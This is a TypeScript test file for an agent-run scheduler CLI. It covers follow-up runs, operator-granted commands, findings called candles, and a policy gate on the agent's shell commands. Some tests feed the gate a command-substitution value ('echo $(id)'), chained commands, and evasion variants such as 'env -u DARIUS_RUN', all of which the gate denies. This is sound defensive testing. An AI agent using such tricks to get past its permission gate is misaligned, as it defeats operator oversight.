  const granted = await runCli(policyCheckCommand, ["--policy", join(runDir, "policy.json")], bashHook("git push  origin main", checkout));
  assert.deepEqual([granted.code, granted.stdout], [0, ""], "the granted line passes the hold list");
  const chained = await runCli(policyCheckCommand, ["--policy", join(runDir, "policy.json")], bashHook("git push origin main; date", checkout));
  assert.equal(chained.code, 2, "a chain is decided as before");

  const listed = (await runCli(runCommand, ["list", "--project", project])).stdout.split("\n");
  assert.match(listed.find((line) => line.startsWith(parent)) ?? "", new RegExp(`followed up by ${child.slice(-6).toLowerCase()}$`, "u"));
  assert.match(listed.find((line) => line.startsWith(child)) ?? "", new RegExp(`follow-up of ${parent.slice(-6).toLowerCase()}$`, "u"));
  const shown = await runCli(runCommand, ["show", child, "--project", project]);
  assert.match(shown.stdout.split("\n")[0] ?? "", new RegExp(`follow-up of ${parent}$`, "u"));
  const json = JSON.parse((await runCli(runCommand, ["show", parent, "--project", project, "--json"])).stdout);
  assert.deepEqual(json.followUps, [child]);
  assert.match((await runCli(runCommand, ["show", parent, "--project", project])).stdout, /question 1: Push main now\? \(recommended: Yes\.\)\n {4}run: git push origin main\n/u);

  const again = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless"]));
  assert.equal(again.code, 0, "a closed follow-up may be followed again");
  assert.equal(JSON.parse(again.stdout).projects[0].rituals[0].surface, "headless", "--headless runs without a tab");
  assert.equal(linesOf(project, "run.acknowledged").length, 1, "the parent is acknowledged once");
});

test("a follow-up leaves failed-today and the handoff to the scheduled runs (0.47.1)", async () => {
  const project = "fu-due";
  const parent = await seedParent(project);
  const store = (): ReturnType<typeof openProject> => openProject(project);
  const slug = { slug: "heartbeat", today: localToday() };
  process.env.FAKE_CLAUDE_MODE = "silent";
  const failed = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless"]));
  const failedRun: string = JSON.parse(failed.stdout).projects[0].rituals[0].run;
  assert.equal(completedLine(project, failedRun)?.outcome, "failed");
  assert.equal(failedTodayRun(readLedger(store()), slug), undefined, "a failed follow-up does not stop the timer's run");

  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_RESULT = JSON.stringify({ v: 1, status: "ok", summary: "pushed", handoff: "The follow-up note." });
  try {
    const done = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless"]));
    const child: string = JSON.parse(done.stdout).projects[0].rituals[0].run;
    assert.equal(completedLine(project, child)?.handoff, "The follow-up note.");
    assert.equal(latestHandoff(store(), readLedger(store()), "heartbeat")?.run, parent, "the handoff stays the parent's");
    delete process.env.FAKE_CLAUDE_RESULT;
    const next: string = JSON.parse((await runCli(runCommand, ["now", "heartbeat", "--project", project, "--json"])).stdout).projects[0].rituals[0].run;
    const prompt = readFileSync(join(store().root, "runs", next, "prompt.md"), "utf8");
    assert.match(prompt, new RegExp(`The previous run of this ritual \\(run ${parent}, completed `, "u"));
    assert.doesNotMatch(prompt, /The follow-up note\./u);
  } finally {
    delete process.env.FAKE_CLAUDE_RESULT;
  }
  appendLine(store(), { who: "test", type: "run.started", item: "ritual/heartbeat", run: "01SCHEDULEDFAIL" });
  appendLine(store(), { who: "test", type: "run.completed", item: "ritual/heartbeat", run: "01SCHEDULEDFAIL", outcome: "failed" });
  assert.equal(failedTodayRun(readLedger(store()), slug), "01SCHEDULEDFAIL", "a scheduled run that failed still counts");
});

test("run follow-up --dry-run prints the grants and the tab it would open, and writes nothing", async () => {
  const project = "fu-dry";
  const parent = await seedParent(project);
  const before = readLedger(openProject(project)).length;
  const runsDir = join(openProject(project).root, "runs");
  const result = await withFakeHerdr({}, () => runCli(runCommand, ["follow-up", parent, "--project", project, "--approve", "1", "--dry-run"]));
  assert.equal(result.code, 0, result.stdout + result.stderr);
  assert.match(result.stdout, new RegExp(`follow-up of run ${parent}, 1 granted line\\(s\\):\n {2}git push origin main`, "u"));
  assert.match(result.stdout, new RegExp(`heartbeat: follow-up of ${parent}, would start with claude, built-in profile, herdr, plan login, a herdr tab in workspace darius-runs, cwd ${join(SANDBOX, `${project}-checkout`)} \\(dry run\\)`, "u"));
  assert.equal(readLedger(openProject(project)).length, before);
  assert.equal(existsSync(runsDir), false, "no run dir");
  assert.deepEqual(herdrCalls().filter((line) => !line.startsWith("status")), [], "no tab");
});

test("run follow-up: the note on run.started is clipped to 500 characters, the prompt keeps it whole, and no note leaves no key (0.88.0)", async () => {
  const project = "fu-note";
  const parent = await seedParent(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const long = `${"word ".repeat(120)}end`;
  const noted = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless", "--note", long]));
  assert.equal(noted.code, 0, noted.stdout + noted.stderr);
  const child: string = JSON.parse(noted.stdout).projects[0].rituals[0].run;
  const note = linesOf(project, "run.started").find((line) => line.run === child)?.note;
  assert.ok(note !== undefined, "the note is on the line");
  assert.equal([...String(note)].length, 500, "clipped to 500 characters");
  assert.ok(String(note).endsWith("…"), "marked as cut");
  assert.ok(long.trim().startsWith(String(note).slice(0, 100)));
  const prompt = readFileSync(join(openProject(project).root, "runs", child, "prompt.md"), "utf8");
  assert.ok(prompt.includes(long.trim()), "the prompt keeps the whole note");

  const bare = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless"]));
  const bareRun: string = JSON.parse(bare.stdout).projects[0].rituals[0].run;
  const started = linesOf(project, "run.started").find((line) => line.run === bareRun);
  assert.ok(started !== undefined && !("note" in started), "no note, no key");
});

/** Why a follow-up of `run` cannot start here; fails the test when it can. */
async function notReady(project: string, run: string): Promise<string> {
  const answer = await followUpReadiness(project, run);
  assert.equal(answer.ready, false, JSON.stringify(answer));
  return answer.ready ? "" : answer.reason;
}

test("follow-up readiness for the web button: ready with the approvable questions, else the reason, and it writes nothing (0.48.0)", async () => {
  const parent = await seedParent("fu-ready");
  const before = readLedger(openProject("fu-ready")).length;
  const ready = await withFakeHerdr({}, () => followUpReadiness("fu-ready", parent));
  assert.deepEqual(ready, {
    ready: true,
    host: hostId(),
    profile: "built-in",
    surface: "herdr",
    questions: [{ n: 1, commands: ["git push origin main"] }],
    items: [{ key: "main-not-pushed", title: "Branch not pushed" }],
  });
  assert.equal(readLedger(openProject("fu-ready")).length, before, "no ledger line");
  assert.equal(existsSync(join(openProject("fu-ready").root, "runs")), false, "no run dir");
  assert.deepEqual(herdrCalls().filter((line) => !line.startsWith("status")), [], "no tab");

  assert.match(await notReady("fu-ready", parent), /^no herdr on \S+: a follow-up opens a herdr tab/u);
  await addProfile("fu-ready-gated", ["--permissions", "gated"]);
  const gated = await seedParent("fu-ready-gated", { marker: 'v = 2\n[defaults]\nfollow_up = "fu-ready-gated"\n' });
  assert.match(await notReady("fu-ready-gated", gated), /^gated profile: profile fu-ready-gated has permissions gated/u);
  const report = await seedParent("fu-ready-report", { mode: "report" });
  assert.match(await notReady("fu-ready-report", report), /^not-followable: ritual heartbeat is in mode report/u);
  const unlinked = await seedParent("fu-ready-unlinked", { link: false });
  assert.match(await withFakeHerdr({}, () => notReady("fu-ready-unlinked", unlinked)), /^no-workdir: a follow-up runs in a checkout/u);
  assert.match(await notReady("fu-ready", "01NOPE"), /^no run 01NOPE in fu-ready/u);
  assert.match(await notReady("fu-nope", parent), /^no project fu-nope/u);
  const elsewhere = await seedParent("fu-ready-elsewhere");
  assert.equal((await runCli(ritualCommand, ["set", "heartbeat", "--project", "fu-ready-elsewhere", "--host", "host-b"])).code, 0);
  // 0.69.0: the page forwards the check to the ritual's host (see the forwarding tests below).
  const forwarded = await followUpReadiness("fu-ready-elsewhere", elsewhere, () => Promise.resolve({ code: 255, stdout: "", stderr: "ssh: connect to host host-b port 22: No route to host\n" }));
  assert.deepEqual(forwarded, { ready: false, host: hostId(), reason: "on host-b: ssh to host-b failed: ssh: connect to host host-b port 22: No route to host", rightHost: "host-b" });
  const open = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", "fu-ready", "--json"])).stdout).run;
  assert.match(await notReady("fu-ready", open), /is running; a follow-up needs a closed run/u);
  assert.match(await withFakeHerdr({}, () => notReady("fu-ready", parent)), new RegExp(`^run ${open.slice(-6).toLowerCase()} of heartbeat is running; a follow-up starts when no run is open$`, "u"));
});

const DECISION_RESULT = {
  v: 1,
  status: "attention",
  summary: "five posts have stale paragraphs",
  items: [{ title: "Stale paragraphs", severity: "medium", state: "needs-decision", target: "five posts", key: "stale-paragraphs" }],
  actions: [],
  questions: [{ text: "Fix the stale paragraphs of these five posts?", recommendation: "Yes." }],
};

test("decision follow-up: a note alone starts a run with no grants, readiness needs no command question (0.65.0)", async () => {
  const project = "fu-decision";
  const parent = await seedParent(project, { result: DECISION_RESULT });
  assert.deepEqual(await withFakeHerdr({}, () => followUpReadiness(project, parent)), {
    ready: true,
    host: hostId(),
    profile: "built-in",
    surface: "herdr",
    questions: [],
    items: [{ key: "stale-paragraphs", title: "Stale paragraphs" }],
  });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await withFakeHerdr({}, () => followUp(parent, project, ["--note", "Fix all five posts", "--headless"]));
  assert.equal(result.code, 0, result.stdout + result.stderr);
  const child: string = JSON.parse(result.stdout).projects[0].rituals[0].run;
  const started = linesOf(project, "run.started").find((line) => line.run === child);
  assert.equal(started?.follow_up_of, parent);
  assert.deepEqual(started?.grants, []);
  const runDir = join(openProject(project).root, "runs", child);
  const policy = JSON.parse(readFileSync(join(runDir, "policy.json"), "utf8"));
  assert.equal("grants" in policy, false, "no grants key");
  assert.equal(policy.follow_up_of, parent);
  const prompt = readFileSync(join(runDir, "prompt.md"), "utf8");
  assert.match(prompt, /\nOperator decision: Fix all five posts\n/u);
  const section = prompt.slice(prompt.indexOf("## Follow-up"), prompt.indexOf("## Protocol"));
  assert.doesNotMatch(section, /Granted lines|```|Operator note/u);
  assert.match(prompt, /No lines are granted\. Carry out the operator's decision within this run's policy/u);
  assert.equal(linesOf(project, "run.acknowledged")[0]?.note, `follow-up ${child}, decision by note`);
});

test("planFollowUp: a note alone is a plan with no grants; no line and no note is a usage error (0.65.0)", () => {
  const parent = "01PARENTRUN000000000000000";
  const base = [bareLine("run.started", parent), bareLine("run.completed", parent, "ritual/heartbeat", { outcome: "complete" })];
  assert.deepEqual(planFollowUp(base, null, { parent, approve: [], grant: [], note: " fix the posts " }), { grants: [], items: [] });
  const nothing = { usage: "nothing to do: pass --approve N, --grant LINE, --item KEY or --note TEXT" };
  assert.deepEqual(planFollowUp(base, null, { parent, approve: [], grant: [] }), nothing);
  assert.deepEqual(planFollowUp(base, null, { parent, approve: [], grant: [], note: " \n\t " }), nothing);
  assert.ok("refused" in planFollowUp([bareLine("run.started", parent)], null, { parent, approve: [], grant: [], note: "x" }), "the other checks stand");
});

test("followUpSection: without grants it prints the decision and the decision rule; with grants the text is as before (0.65.0)", () => {
  const result: RunResult = { v: 1, status: "attention", summary: "s", metrics: [], items: [], actions: [], questions: [] };
  const none = followUpSection({ parent: "01P", approved: [], grants: [], note: "Fix all five" }, result).join("\n");
  assert.match(none, /\nOperator decision: Fix all five\n/u);
  assert.doesNotMatch(none, /Granted lines|```|Operator note/u);
  assert.match(none, /No lines are granted\. Carry out the operator's decision within this run's policy: may and hold apply as usual, and the procedure's rules for writes \(checks before a write, before-states, verify after\) still hold\. Verify each change\./u);
  const some = followUpSection({ parent: "01P", approved: [], grants: ["date"], note: "go" }, result).join("\n");
  assert.match(some, /\nOperator note: go\n\nGranted lines\. The gate passes each exactly as written/u);
  assert.match(some, /```bash\ndate\n```/u);
  assert.match(some, /Run the granted lines as written, then verify each result\./u);
  assert.doesNotMatch(some, /Operator decision|No lines are granted/u);
});

/** One bare ledger line, for the pure checks of planFollowUp. */
function bareLine(type: string, run: string, item = "ritual/heartbeat", extra: Record<string, string> = {}): LedgerLine {
  return { v: 1, id: `${type}-${run}`, at: "2026-10-01T08:00:00Z", host: "host-a", who: "test", project: "p", type, item, run, ...extra };
}

test("a follow-up waits while any run of the project is running; a held run does not stop it (0.48.0)", () => {
  const parent = "01PARENTRUN000000000000000";
  const other = "01OTHERRUN0000000000ABCDEF";
  const result: RunResult = { v: 1, status: "attention", summary: "s", metrics: [], items: [], actions: [], questions: [{ text: "Push?", commands: ["git push origin main"] }] };
  const base = [bareLine("run.started", parent), bareLine("run.completed", parent, "ritual/heartbeat", { outcome: "complete" })];
  const request = { parent, approve: [1], grant: [] };
  const granted = { grants: ["git push origin main"], items: [] };
  assert.deepEqual(planFollowUp(base, result, request), granted);
  const running = [...base, bareLine("run.started", other, "ritual/sweep")];
  assert.deepEqual(planFollowUp(running, result, request), { refused: "run abcdef of sweep is running; a follow-up starts when no run is open" });
  const held = [...running, bareLine("run.held", other, "ritual/sweep")];
  assert.deepEqual(planFollowUp(held, result, request), granted, "a held run is fine");
  assert.ok("refused" in planFollowUp([...held, bareLine("run.resumed", other, "ritual/sweep")], result, request), "a resumed run runs again");
  assert.deepEqual(planFollowUp([...held, bareLine("run.completed", other, "ritual/sweep")], result, request), granted, "a closed run is fine");
  const vigil = [...base, bareLine("run.started", "01VIGILRUN0000000000VVVVVV", "vigil/soak")];
  assert.deepEqual(planFollowUp(vigil, result, request), { refused: "run vvvvvv of vigil/soak is running; a follow-up starts when no run is open" });
});

test("the run page data links a follow-up and its parent (0.48.0)", async () => {
  const project = "fu-links";
  const parent = await seedParent(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--headless"]));
  const child: string = JSON.parse(result.stdout).projects[0].rituals[0].run;
  assert.deepEqual([runDetail(project, parent)?.followUpOf, runDetail(project, parent)?.followUps], [null, [child]]);
  assert.deepEqual([runDetail(project, child)?.followUpOf, runDetail(project, child)?.followUps], [parent, []]);
});

// --- candles (0.107.0) ---------------------------------------------------------------------

const CANDLE_RESULT = {
  v: 1,
  status: "attention",
  summary: "one candle",
  items: [{ title: "Vulnerable dependency", severity: "high", state: "needs-decision", target: "web/package.json", key: "dep/cve-1", candle: true, proposal: { proposed: "Update it." }, decision: { what: "One dependency has a known hole.", impact: "not known", done: "Nothing yet.", options: [{ choice: "Update", effect: "The hole closes." }], recommend: "Update." } }],
};

test("the run prompt documents the candle field and lists the open candles of this ritual", async () => {
  const ritual: Ritual = { id: "x", kind: "ritual", slug: "r", title: "R", created: "", updated: "", tags: [], cadence: "1d", anchor: "due", policy: { mode: "report", may: [], hold: [] } };
  const prompt = buildPrompt({ project: "acme-web", run: "r1", ritual, body: "Do it.", candles: ["- {dep/cve-1} high lit: Vulnerable dependency (since 2026-11-01)"] });
  assert.match(prompt, /## Open candles\n\nThese candles of this ritual are open\..*\n\n- \{dep\/cve-1\} high lit: Vulnerable dependency \(since 2026-11-01\)\n/u);
  assert.ok(prompt.indexOf("## Open candles") < prompt.indexOf("## Protocol"));
  assert.match(prompt, /`"candle": true` on an item lights a candle/u);
  assert.match(prompt, /A candle replaces a question about the same matter/u);
  assert.match(prompt, /it cannot run `darius candle light` or settle a candle/u);
  const none = buildPrompt({ project: "acme-web", run: "r1", ritual, body: "Do it." });
  assert.doesNotMatch(none, /## Open candles/u, "no candles, no section");
  assert.match(none, /`"candle": true` on an item lights a candle/u, "the field is documented either way");

  const project = "fl-prompt";
  const parent = await seedParent(project, { result: CANDLE_RESULT });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const now = await runCli(runCommand, ["now", "heartbeat", "--project", project, "--json"]);
  assert.equal(now.code, 0, now.stdout + now.stderr);
  const child: string = JSON.parse(now.stdout).projects[0].rituals[0].run;
  assert.notEqual(child, parent);
  const scheduled = readFileSync(join(openProject(project).root, "runs", child, "prompt.md"), "utf8");
  assert.match(scheduled, /- \{dep\/cve-1\} high lit: Vulnerable dependency \[web\/package\.json\] \(since /u);
  assert.doesNotMatch(scheduled, /## Open findings/u, "a candle item is no finding");
});

test("candle answer --follow-up starts the follow-up first and writes the answer with its run; the item keeps its flag", async () => {
  const project = "fl-follow";
  const parent = await seedParent(project, { result: CANDLE_RESULT });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const answered = await withFakeHerdr({}, () => runCli(candleCommand, ["answer", "dep/cve-1", "--note", "Update it", "--follow-up", "--who", "op", "--project", project, "--json"]));
  assert.equal(answered.code, 0, answered.stdout + answered.stderr);
  const out = JSON.parse(answered.stdout);
  const child: string = out.followUpRun;
  assert.equal(out.ok, true, "stdout holds one JSON object: the verb's answer");
  assert.equal(out.runExit, 0);
  assert.match(answered.stderr, new RegExp(`darius run follow-up: started run ${child} on `, "u"), "the web waits for this line");

  const started = linesOf(project, "run.started").find((line) => line.run === child);
  assert.equal(started?.follow_up_of, parent);
  assert.deepEqual(started?.items, ["dep/cve-1"]);
  assert.equal(started?.note, "Update it");
  const [line] = linesOf(project, "candle.answered");
  assert.equal(line?.follow_up_run, child);
  assert.equal(line?.note, "Update it");
  assert.equal(line?.severity, "high");
  assert.equal(line?.who, "op");
  const ledger = readLedger(openProject(project));
  const at = (type: string): number => ledger.findIndex((one) => one.type === type && (one.run === child || type === "candle.answered"));
  assert.ok(at("run.started") < at("candle.answered"), "the run started first");
  assert.ok(at("candle.answered") < at("run.completed"), "the answer is written before the run works");

  const prompt = readFileSync(join(openProject(project).root, "runs", child, "prompt.md"), "utf8");
  assert.match(prompt, /## Open candles/u, "a follow-up may put the candle out, so it sees it");
  assert.match(prompt, /- key: dep\/cve-1\n[\s\S]*candle: this item is a candle\. Report it with `"candle": true`/u);

  const shown = JSON.parse((await runCli(candleCommand, ["show", "dep/cve-1", "--project", project, "--json"])).stdout);
  assert.equal(shown.candle.answered.followUpRun, child);
  const again = await withFakeHerdr({}, () => runCli(candleCommand, ["answer", "dep/cve-1", "--note", "Again", "--follow-up", "--project", project]));
  assert.equal(again.code, 1, "a double tap starts no second follow-up");
  assert.match(again.stdout, /is already answered by op; relight it to answer again/u);
  assert.equal(linesOf(project, "run.started").filter((one) => one.follow_up_of === parent).length, 1);
});

test("candle answer --follow-up writes no answer when the follow-up did not start", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  const answer = (project: string): Promise<CliRun> => withFakeHerdr({}, () => runCli(candleCommand, ["answer", "dep/cve-1", "--note", "Fix", "--follow-up", "--project", project]));

  const busy = "fl-busy";
  await seedParent(busy, { result: CANDLE_RESULT });
  const open: string = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", busy, "--json"])).stdout).run;
  const running = await answer(busy);
  assert.equal(running.code, 1, running.stdout);
  assert.match(running.stdout, /is running; a follow-up starts when no run is open/u);
  assert.match(running.stderr, /the follow-up did not start, so candle 'dep\/cve-1' stays lit/u);
  assert.equal(linesOf(busy, "candle.answered").length, 0);
  await runCli(runCommand, ["complete", open, "--project", busy, "--outcome", "failed"]);

  const off = "fl-off";
  await seedParent(off, { result: CANDLE_RESULT, mode: "off" });
  const skipped = await answer(off);
  assert.equal(skipped.code, 1, skipped.stdout + skipped.stderr);
  assert.equal(linesOf(off, "candle.answered").length, 0, "a skipped run leaves no answer");

  const pinned = "fl-host";
  await seedParent(pinned, { result: CANDLE_RESULT });
  const store = openProject(pinned);
  const doc = store.readItem<Ritual>("ritual", "heartbeat");
  assert.ok(doc !== null);
  store.writeItem({ header: { ...doc.header, host: "host-b" }, body: doc.body }, { who: "test" });
  const elsewhere = await answer(pinned);
  assert.equal(elsewhere.code, 1, elsewhere.stdout);
  assert.match(elsewhere.stdout, /which runs on host-b: ssh host-b darius candle answer dep\/cve-1 /u, "the verb for that host, so the answer is written with it");
  assert.equal(linesOf(pinned, "candle.answered").length, 0);
});

test("policy-check: no run writes a candle, even with may Bash(darius *); a read passes", async () => {
  for (const gate of [undefined, "full"]) {
    const project = `pc-no-candle-${gate ?? "shell"}`;
    const { policyFile } = seedRunningRun(project, "act");
    if (gate !== undefined) writeFileSync(policyFile, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), gate }));
    for (const command of ["darius candle light k --title T --severity high", "env -u DARIUS_RUN darius candle accept k", "/home/u/.local/bin/darius candle blow-out k", "darius 'candle' \"answer\" k --note n"]) {
      const result = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(command));
      assert.equal(result.code, 2, command);
      assert.match(result.stdout, /a run never lights or settles a candle by command/u, command);
    }
    for (const command of ["darius candle list", "darius candle show k"]) {
      const read = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(command));
      assert.deepEqual([read.code, read.stdout], [0, ""], command);
    }
    assert.equal(linesOf(project, "run.held").length, 0, "a deny, not a hold");
  }
});

test("run follow-up refuses what it cannot run, each with one line, and starts nothing", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  const usage = async (project: string, parent: string, extra: string[], reason: RegExp): Promise<void> => {
    await assert.rejects(withFakeHerdr({}, () => followUp(parent, project, extra)), reason);
  };
  const refused = async (project: string, parent: string, extra: string[], reason: RegExp): Promise<void> => {
    const started = linesOf(project, "run.started").length;
    const result = await withFakeHerdr({}, () => followUp(parent, project, extra));
    assert.equal(result.code, 1, result.stdout);
    assert.match(`${result.stdout}\n${result.stderr}`, reason);
    assert.equal(linesOf(project, "run.started").length, started, "no run started");
  };

  const parent = await seedParent("fu-refuse");
  await usage("fu-refuse", parent, ["--approve", "2"], /question 2 lists no commands; use --grant/u);
  await usage("fu-refuse", parent, ["--approve", "3"], /has 2 question\(s\) in its result; there is no question 3/u);
  await usage("fu-refuse", parent, ["--approve", "x"], /--approve must name a question by its number/u);
  await usage("fu-refuse", parent, ["--grant", "cd tools && pnpm cli x"], /--grant "cd tools && pnpm cli x" is not one plain command: more than one command/u);
  await usage("fu-refuse", parent, ["--grant", "echo $(id)"], /not one plain command/u);
  await usage("fu-refuse", parent, [], /nothing to do: pass --approve N, --grant LINE, --item KEY or --note TEXT/u);
  await usage("fu-refuse", parent, ["--note", "   "], /nothing to do: pass --approve N, --grant LINE, --item KEY or --note TEXT/u);
  await usage("fu-refuse", "01NOPE", ["--grant", "date"], /no run '01NOPE'/u);

  const open = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", "fu-refuse", "--json"])).stdout).run;
  await refused("fu-refuse", open, ["--grant", "date"], /is running; a follow-up needs a closed run/u);
  await refused("fu-refuse", parent, ["--grant", "date"], /run \w{6} of heartbeat is running; a follow-up starts when no run is open/u);
  await runCli(runCommand, ["complete", open, "--project", "fu-refuse", "--outcome", "failed"]);
  await refused("fu-refuse", open, ["--grant", "date"], /ended failed; a follow-up needs a complete run/u);

  appendLine(openProject("fu-refuse"), { who: "test", type: "run.started", item: "ritual/heartbeat", run: "01OPENFOLLOWUP", follow_up_of: parent });
  await refused("fu-refuse", parent, ["--grant", "date"], /follow-up 01OPENFOLLOWUP of run '\S+' is still open; finish it first/u);

  const report = await seedParent("fu-report", { mode: "report" });
  await refused("fu-report", report, ["--approve", "1"], /not-followable: ritual heartbeat is in mode report; set --mode act, or run the lines by hand/u);

  const capped = await seedParent("fu-capped", { marker: 'max_mode = "report"\n' });
  await refused("fu-capped", capped, ["--approve", "1"], /policy-capped: mode act is above max_mode = "report"/u);

  const unlinked = await seedParent("fu-unlinked", { link: false });
  await refused("fu-unlinked", unlinked, ["--approve", "1"], /no-workdir: a follow-up runs in a checkout of fu-unlinked, and none is linked on this host/u);

  const pinned = await seedParent("fu-pinned");
  assert.equal((await runCli(ritualCommand, ["set", "heartbeat", "--project", "fu-pinned", "--host", "host-b"])).code, 0);
  await refused("fu-pinned", pinned, ["--approve", "1"], /"host":"host-b","why":"pinned","command":"ssh host-b darius run follow-up \S+ --project fu-pinned --json --approve 1"/u);

  await addProfile("fu-gated", ["--permissions", "gated"]);
  const gated = await seedParent("fu-gated", { marker: 'v = 2\n[defaults]\nfollow_up = "fu-gated"\n' });
  await refused("fu-gated", gated, ["--approve", "1"], /not-followable: profile fu-gated has permissions gated, .*name a profile with permissions = "skip" in \[defaults\] follow_up of \.darius\.toml/u);

  const noHerdr = await seedParent("fu-no-herdr");
  const started = linesOf("fu-no-herdr", "run.started").length;
  const down = await followUp(noHerdr, "fu-no-herdr", ["--approve", "1"]);
  assert.equal(down.code, 1);
  assert.match(down.stderr, /not-followable: a follow-up opens a herdr tab, and .*; start herdr, or pass --headless/u);
  assert.equal(linesOf("fu-no-herdr", "run.started").length, started);

  process.env.DARIUS_RUN = "01INSIDE";
  try {
    await refused("fu-refuse", parent, ["--approve", "1"], /run follow-up is for a person; a run darius started cannot start one/u);
  } finally {
    delete process.env.DARIUS_RUN;
  }

  appendLine(openProject("fu-vigil", { create: true }), { who: "test", type: "run.started", item: "vigil/soak", run: "01VIGILRUN" });
  await usage("fu-vigil", "01VIGILRUN", ["--grant", "date"], /belongs to vigil\/soak; only a ritual run has follow-ups/u);
});

// --- approved proposals, follow_up_may, headless rituals, forwarding (0.69.0) -------------------

const PROPOSAL_RESULT = {
  v: 1,
  status: "attention",
  summary: "two pages could rank better; one link is broken",
  items: [
    {
      key: "post-12/title",
      title: "Title misses the main query",
      severity: "medium",
      state: "needs-decision",
      target: "post 12",
      detail: "Rank 8 for the main query.\nThe title does not hold it.",
      proposal: { current: "Old title", proposed: "New title with the query", why: "The query is missing.", effect: "Rank 8 to top 5 in four weeks." },
    },
    { key: "post-40/intro", title: "Intro is thin", severity: "low", state: "needs-decision", target: "post 40", proposal: { proposed: "A longer intro" } },
    { key: "link-3", title: "Broken link", severity: "high", state: "open", target: "post 3" },
    { key: "done-1", title: "Old banner", severity: "low", state: "fixed" },
  ],
  actions: [],
  questions: [],
};

test("--item: an unknown key, a key of an item in another state and a key given twice are usage errors; nothing starts", async () => {
  const project = "fu-items-refuse";
  const parent = await seedParent(project, { result: PROPOSAL_RESULT });
  const started = linesOf(project, "run.started").length;
  const usage = (extra: string[], reason: RegExp): Promise<void> => assert.rejects(withFakeHerdr({}, () => followUp(parent, project, extra)), reason);
  await usage(["--item", "post-99/x"], new RegExp(`run '${parent}' has no item with key 'post-99/x'`, "u"));
  await usage(["--item", "link-3"], new RegExp(`item 'link-3' of run '${parent}' is open; only a needs-decision item can be approved`, "u"));
  await usage(["--item", "done-1"], /item 'done-1' of run '\S+' is fixed; only a needs-decision item can be approved/u);
  await usage(["--item", "post-12/title", "--item", "post-12/title"], /--item 'post-12\/title' is given twice/u);
  assert.equal(linesOf(project, "run.started").length, started);
  const twice = { ...PROPOSAL_RESULT, items: [PROPOSAL_RESULT.items[0], { ...PROPOSAL_RESULT.items[1], key: "post-12/title" }] };
  const dupParent = await seedParent("fu-items-dup", { result: twice });
  await assert.rejects(withFakeHerdr({}, () => followUp(dupParent, "fu-items-dup", ["--item", "post-12/title"])), /has 2 items with key 'post-12\/title'; an item is approved by a key that only one item has/u);
});

test("--item: the prompt prints each approved proposal in full and the other open items as one line; run.started and the ack note name the keys", async () => {
  const project = "fu-items";
  const parent = await seedParent(project, { result: { ...PROPOSAL_RESULT, questions: [{ text: "Push?", commands: ["git push origin main"] }] } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await withFakeHerdr({}, () => followUp(parent, project, ["--item", "post-12/title", "--approve", "1", "--headless"]));
  assert.equal(result.code, 0, result.stdout + result.stderr);
  const child: string = JSON.parse(result.stdout).projects[0].rituals[0].run;
  assert.match(result.stderr, new RegExp(`^darius run follow-up: started run ${child} on ${hostId()}$`, "mu"), "the web reads the run id from this line");
  const started = linesOf(project, "run.started").find((line) => line.run === child);
  assert.deepEqual([started?.approved, started?.items, started?.grants], [[1], ["post-12/title"], ["git push origin main"]]);
  assert.equal(linesOf(project, "run.acknowledged").find((line) => line.run === parent)?.note, `follow-up ${child}, approved 1, items post-12/title`);
  const prompt = readFileSync(join(openProject(project).root, "runs", child, "prompt.md"), "utf8");
  const section = prompt.slice(prompt.indexOf("## Follow-up"), prompt.indexOf("## Protocol"));
  assert.match(section, /Approved proposals\. The operator approved this item of that run, each by its key:\n\n- key: post-12\/title\n {2}title: Title misses the main query\n {2}target: post 12\n {2}detail: Rank 8 for the main query\.\n {4}The title does not hold it\.\n {2}current: Old title\n {2}proposed: New title with the query\n {2}why: The query is missing\.\n {2}expected effect: Rank 8 to top 5 in four weeks\.\n/u);
  assert.match(section, /Other open items of that run, not approved:\n- low needs-decision: Intro is thin \[post 40\] \{post-40\/intro\}\n- high open: Broken link \[post 3\] \{link-3\}\n/u);
  assert.doesNotMatch(section, /A longer intro|Old banner/u, "an unapproved proposal and a fixed item are not printed");
  const rule = "Carry out exactly the approved proposals above, within this run's policy: may and hold apply as usual, and the procedure's rules for writes (checks before a write, before-states, verify after) still hold. Do not act on any other open item of that run. " +
    `Print the approved text with \`darius run proposal ${parent} <key>\` (add \`--field current\` for the text there now) and pipe it into the write, so the page gets exactly the approved text, byte for byte. Do not retype it or quote it on the command line. ` +
    "Verify each change. In your result, report each approved key once, with the parent's key: state fixed when the change is made and verified; state open, with the reason in detail, when it could not be done. Do not copy the proposal into the item. List each write you made as an action.";
  assert.ok(section.includes(rule), section);
  assert.match(section, /Run the granted lines as written, then verify each result\./u);
});

test("followUpSection: without approved items the text is as before; with only items no line is granted", () => {
  const result: RunResult = { v: 1, status: "attention", summary: "s", metrics: [], items: [{ key: "k", title: "T", severity: "low", state: "needs-decision", proposal: { proposed: "P" } }], actions: [], questions: [] };
  const plain = followUpSection({ parent: "01P", approved: [], grants: [], note: "Fix all five" }, result).join("\n");
  assert.match(plain, /Open items of that run:\n- low needs-decision: T \{k\}/u);
  assert.match(plain, /No lines are granted\. Carry out the operator's decision/u);
  const items = followUpSection({ parent: "01P", approved: [], grants: [], items: ["k"], note: "keep the tone" }, result).join("\n");
  assert.match(items, /\nOperator note: keep the tone\n/u, "with an approved item the note is a note, not the decision");
  assert.doesNotMatch(items, /Granted lines|No lines are granted|Open items of that run/u);
